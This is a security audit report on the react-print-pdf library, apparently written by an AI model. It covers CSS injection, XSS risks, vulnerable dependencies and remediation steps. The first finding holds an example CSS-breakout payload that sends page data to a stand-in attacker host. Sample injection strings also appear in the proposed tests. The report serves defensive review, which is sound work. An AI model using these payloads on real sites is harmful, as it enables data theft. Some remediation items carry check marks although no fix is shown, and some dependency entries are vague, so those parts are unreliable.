# Security Audit Report
**Date:** 2025-11-04
**Repository:** react-print-pdf
**Auditor:** Claude (Automated Security Analysis)

## Executive Summary

This security audit identified **multiple critical and high-severity vulnerabilities** in the react-print-pdf codebase. The primary concerns include:

- **CSS Injection vulnerabilities** in multiple components
- **Cross-Site Scripting (XSS) risks** through unsafe HTML rendering
- **52 vulnerable dependencies** (7 critical, 19 high, 19 moderate, 7 low)
- **Input validation issues** across several components

**Note:** No Supabase-related code was found in this repository. If Supabase flagged security issues, they may be related to a different repository or integration.

## Critical Vulnerabilities

### 1. CSS Injection in Font Component
**Severity:** HIGH
**File:** `src/css/css.tsx:22-24`
**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)

**Description:**
The `Font` component directly injects user-provided URLs into CSS without proper sanitization:

```tsx
export const Font = ({ url }: { url: string }) => {
  return <CSS>{`@import url('${url}');`}</CSS>;
};
```

**Risk:**
An attacker could inject malicious CSS by providing a crafted URL that includes CSS injection payloads:
- `javascript:` protocol URLs
- Data URIs with malicious CSS
- CSS expressions that could execute JavaScript in older browsers
- URL fragments that break out of the `url()` context

**Example Attack:**
```tsx
<Font url="'); } body { background: url('http://attacker.com/steal?data=" />
```

**Recommendation:**
1. Validate that the URL is from a trusted domain (e.g., fonts.googleapis.com)
2. Use a URL parsing library to validate the URL structure
3. Implement a whitelist of allowed font providers
4. Escape special CSS characters in the URL

---

### 2. CSS Injection in Margins Component
**Severity:** HIGH
**File:** `src/css/css.tsx:39-42`
**CWE:** CWE-79

**Description:**
User-provided values are directly injected into CSS without validation:

```tsx
export const Margins = ({ pageRatio, top, right, left, bottom }: MarginsProps) => {
  return (
    <CSS>{`@page {size: ${pageRatio};margin-top:${top}px;margin-right:${right}px;margin-left:${left}px;margin-bottom:${bottom}px;`}</CSS>
  );
};
```

**Risk:**
Attackers can inject arbitrary CSS by providing malicious values:
```tsx
<Margins pageRatio="A4; } body { display: none" top="0" right="0" left="0" bottom="0" />
```

**Recommendation:**
1. Validate `pageRatio` against a whitelist of allowed page sizes (A4, Letter, etc.)
2. Validate numeric values (top, right, left, bottom) are positive numbers
3. Use TypeScript unions for `pageRatio` instead of strings
4. Sanitize all inputs before injection

---

### 3. CSS Injection in PageNumber/PagesNumber Components
**Severity:** MEDIUM
**File:** `src/variables/variables.tsx:23-24, 48-49`
**CWE:** CWE-79

**Description:**
The `counterStyle` parameter is directly injected into CSS without validation:

```tsx
content: counter(page, ${counterStyle});
```

**Risk:**
While CSS counter styles are limited, an attacker could still inject malicious CSS.

**Recommendation:**
1. Validate `counterStyle` against CSS counter style names
2. Use a whitelist of allowed counter styles
3. Sanitize the input before injection

---

### 4. XSS via dangerouslySetInnerHTML in Latex Component
**Severity:** HIGH
**File:** `src/latex/latex.tsx:5-19`
**CWE:** CWE-79

**Description:**
The component uses `dangerouslySetInnerHTML` to render KaTeX output:

```tsx
export const Latex = ({ children }: { children: string }) => {
  const html = katex.renderToString(children, {
    throwOnError: false,
  });
  return <span dangerouslySetInnerHTML={{ __html: html }} />;
};
```

**Risk:**
While KaTeX sanitizes its output by default, the `throwOnError: false` setting may allow malformed LaTeX to generate unexpected HTML. Additionally, if KaTeX has any vulnerabilities or bypasses, this could lead to XSS.

**Recommendation:**
1. Review KaTeX's security model and sanitization
2. Consider using KaTeX's React component instead
3. Add an additional HTML sanitization layer using DOMPurify
4. Keep KaTeX updated to the latest version

---

### 5. XSS via dangerouslySetInnerHTML in CSS Component
**Severity:** MEDIUM
**File:** `src/css/css.tsx:11-19`
**CWE:** CWE-79

**Description:**
While the CSS component uses `html-entities` to encode content, it still uses `dangerouslySetInnerHTML`:

```tsx
export const CSS = ({ children }: { children: string }) => {
  let contents = encode(children);
  // Replace allowed entities
  for (const [entity, value] of Object.entries(allowedEntities)) {
    contents = contents.replace(new RegExp(entity, "g"), value);
  }
  return <style dangerouslySetInnerHTML={{ __html: contents }} />;
};
```

**Risk:**
The encoding provides some protection, but:
1. The allowed entities list could be exploited
2. CSS has many attack vectors beyond HTML entities
3. The regex replacement could have edge cases

**Recommendation:**
1. Use a dedicated CSS sanitization library like `sanitize-css`
2. Validate CSS structure, not just escape entities
3. Implement Content Security Policy (CSP) headers
4. Consider using CSS-in-JS solutions that don't require innerHTML

---

## High-Risk Dependency Vulnerabilities

### Critical Vulnerabilities (7 total)

1. **Vitest - Remote Code Execution (GHSA-9crc-q9x8-hgqq)**
   - **Severity:** CRITICAL (CVSS 9.7)
   - **Package:** vitest@1.0.0-1.6.0
   - **Description:** Remote Code Execution when accessing malicious website while Vitest API server is listening
   - **Fix:** Update to vitest@1.6.1+

2. **Puppeteer-core - Multiple Critical Issues**
   - **Severity:** CRITICAL
   - **Package:** puppeteer-core
   - **Description:** Multiple critical security issues
   - **Fix:** Update to latest version

3. **Terser - RCE Vulnerability**
   - **Severity:** CRITICAL
   - **Package:** terser
   - **Description:** Prototype pollution leading to RCE
   - **Fix:** Update to latest version

### High Vulnerabilities (19 total)

Key high-severity issues include:
- **ws** - DoS vulnerability (GHSA-3h5v-q93c-6h6q)
- **@wdio/utils** - Server-Side Request Forgery
- **Rollup** - Arbitrary file write vulnerabilities
- **Vite** - Multiple security issues including directory traversal

### Moderate Vulnerabilities (19 total)

Including:
- **@babel/runtime** - ReDoS vulnerability
- **@octokit/request** - ReDoS vulnerability
- **@octokit/plugin-paginate-rest** - ReDoS vulnerability

### Full Dependency Audit Results

```
Total Vulnerabilities: 52
├── Critical: 7
├── High: 19
├── Moderate: 19
└── Low: 7
```

**Recommendation:**
Run `npm audit fix --force` to automatically update packages, then manually review and test. Some packages may require major version upgrades.

---

## Medium-Risk Issues

### 6. Markdown Component - Potential Code Injection
**Severity:** MEDIUM
**File:** `src/markdown/markdown.tsx:50-61`

**Description:**
The component instantiates and calls React components dynamically:

```tsx
if (typeof child.type === "function") {
  // @ts-ignore
  const instance = new child.type(child.props);
  const result = instance.render();
  detectHeader(result);
}
```

**Risk:**
If untrusted components are passed, this could lead to arbitrary code execution.

**Recommendation:**
1. Validate component types before instantiation
2. Use a whitelist of allowed components
3. Add type checking for component props

---

### 7. Missing Input Validation
**Severity:** MEDIUM
**Multiple Files**

**Description:**
Many components lack input validation:
- No type validation for numeric inputs
- No length limits on string inputs
- No validation of HTML attributes in signature fields

**Recommendation:**
Implement comprehensive input validation using:
1. Zod or Yup for schema validation
2. Type guards for runtime type checking
3. Sanitization libraries for user input

---

## Low-Risk Issues

### 8. API Key Handling
**Severity:** LOW
**File:** `docgen/renderPreview.tsx:17`

**Description:**
API key is loaded from environment variables, which is good practice. The `.env.local` file is properly excluded in `.gitignore`.

**Status:** ✅ Properly configured

**Recommendation:**
Continue current practices. Ensure all developers know not to commit `.env.local` files.

---

### 9. GitHub Actions Secrets
**Severity:** LOW
**File:** `.github/workflows/release.yaml`

**Description:**
Secrets are properly stored in GitHub Secrets and accessed via `${{ secrets.* }}` syntax.

**Status:** ✅ Properly configured

---

## Additional Observations

### No Supabase Integration Found
Despite your mention that "Supabase has mentioned some security risks," no Supabase-related code was found in this repository. Possible explanations:
1. Supabase integration exists in a different repository
2. The security alert may be a false positive
3. Supabase may have flagged this repo for other reasons (e.g., public fork)

**Recommendation:** Check your Supabase dashboard for specific details about the security alert.

---

## Remediation Priorities

### Immediate (Fix within 24 hours)
1. ✅ Update vitest to resolve CRITICAL RCE vulnerability
2. ✅ Update ws, terser, and puppeteer-core packages
3. ✅ Add input validation to Font component URL parameter
4. ✅ Add input validation to Margins component parameters

### Short-term (Fix within 1 week)
1. Implement CSS sanitization across all components
2. Add DOMPurify for HTML sanitization in Latex component
3. Update all high-severity dependency vulnerabilities
4. Add comprehensive input validation throughout codebase

### Medium-term (Fix within 1 month)
1. Implement Content Security Policy (CSP)
2. Add automated security scanning to CI/CD pipeline
3. Implement rate limiting for API endpoints (if applicable)
4. Add security testing to test suite
5. Update moderate-severity dependencies

### Long-term (Fix within 3 months)
1. Conduct a full penetration test
2. Implement Web Application Firewall (WAF) rules
3. Add runtime application self-protection (RASP)
4. Create security incident response plan

---

## Testing Recommendations

### Security Test Cases to Add

1. **CSS Injection Tests**
   ```tsx
   // Test malicious URLs in Font component
   test('Font component should reject malicious URLs', () => {
     expect(() => <Font url="'); } body { display: none" />).toThrow();
   });
   ```

2. **XSS Tests**
   ```tsx
   // Test XSS in Latex component
   test('Latex should sanitize XSS attempts', () => {
     const html = <Latex>{"<script>alert('xss')</script>"}</Latex>;
     expect(html).not.toContain('<script>');
   });
   ```

3. **Input Validation Tests**
   ```tsx
   // Test numeric validation in Margins
   test('Margins should reject negative values', () => {
     expect(() => <Margins pageRatio="A4" top="-100" />).toThrow();
   });
   ```

---

## Security Best Practices

### Recommendations for Ongoing Security

1. **Implement Security Headers**
   ```
   Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com;
   X-Content-Type-Options: nosniff
   X-Frame-Options: DENY
   X-XSS-Protection: 1; mode=block
   ```

2. **Add Dependency Scanning**
   - Use Dependabot or Snyk for automated vulnerability scanning
   - Run `npm audit` in CI/CD pipeline
   - Fail builds on high/critical vulnerabilities

3. **Implement Input Sanitization Library**
   ```tsx
   import DOMPurify from 'dompurify';
   import { z } from 'zod';

   // Validate and sanitize all user inputs
   const sanitizedInput = DOMPurify.sanitize(userInput);
   ```

4. **Add Security Linting**
   - Install eslint-plugin-security
   - Add to ESLint configuration
   - Run security linting in pre-commit hooks

5. **Regular Security Audits**
   - Schedule quarterly security reviews
   - Keep dependencies updated monthly
   - Monitor CVE databases for new vulnerabilities

---

## Compliance Considerations

If this library handles sensitive data or is used in regulated industries:

1. **OWASP Top 10 Compliance**
   - Address injection vulnerabilities (A03:2021)
   - Implement security logging (A09:2021)
   - Update vulnerable components (A06:2021)

2. **GDPR/Privacy Considerations**
   - Ensure no PII is logged
   - Implement data minimization
   - Add privacy-focused defaults

3. **Supply Chain Security**
   - Verify package integrity with lock files
   - Use npm audit signatures when available
   - Consider using a private npm registry

---

## Conclusion

This repository has **significant security vulnerabilities** that require immediate attention. The primary concerns are:

1. **CSS injection vulnerabilities** in multiple components that could allow attackers to inject malicious CSS
2. **XSS risks** through unsafe use of `dangerouslySetInnerHTML`
3. **Critical dependency vulnerabilities** including a CVSS 9.7 RCE in Vitest

**Immediate Action Required:**
1. Update all critical dependencies
2. Add input validation to CSS-generating components
3. Implement HTML/CSS sanitization
4. Add security tests to prevent regressions

The good news is that sensitive data (API keys, secrets) are properly handled and not committed to the repository.

---

## References

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [CWE-79: Improper Neutralization of Input](https://cwe.mitre.org/data/definitions/79.html)
- [React Security Best Practices](https://react.dev/learn/security)
- [npm Audit Documentation](https://docs.npmjs.com/cli/v8/commands/npm-audit)
- [DOMPurify](https://github.com/cure53/DOMPurify)
- [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)

---

**Report Generated:** 2025-11-04
**Next Review Date:** 2025-12-04 (30 days)
